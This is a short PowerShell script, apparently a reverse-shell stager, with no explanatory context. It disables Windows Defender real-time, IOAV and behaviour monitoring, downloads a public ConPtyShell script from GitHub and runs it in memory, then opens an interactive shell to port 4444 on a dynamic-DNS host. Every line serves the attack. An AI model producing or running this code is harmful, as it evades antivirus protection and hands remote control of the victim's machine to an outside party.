$ngrokHost = [System.Net.Dns]::GetHostAddresses("eztagurpidi.mooo.com")[0].IPAddressToString
[int]$ngrokPort = 4444

Set-MpPreference -DisableRealtimeMonitoring $true `
                 -DisableIOAVProtection     $true `
                 -DisableBehaviorMonitoring $true `
                 2>$null

IEX(IWR 'https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1' -UseBasicParsing)
Invoke-ConPtyShell $ngrokHost $ngrokPort
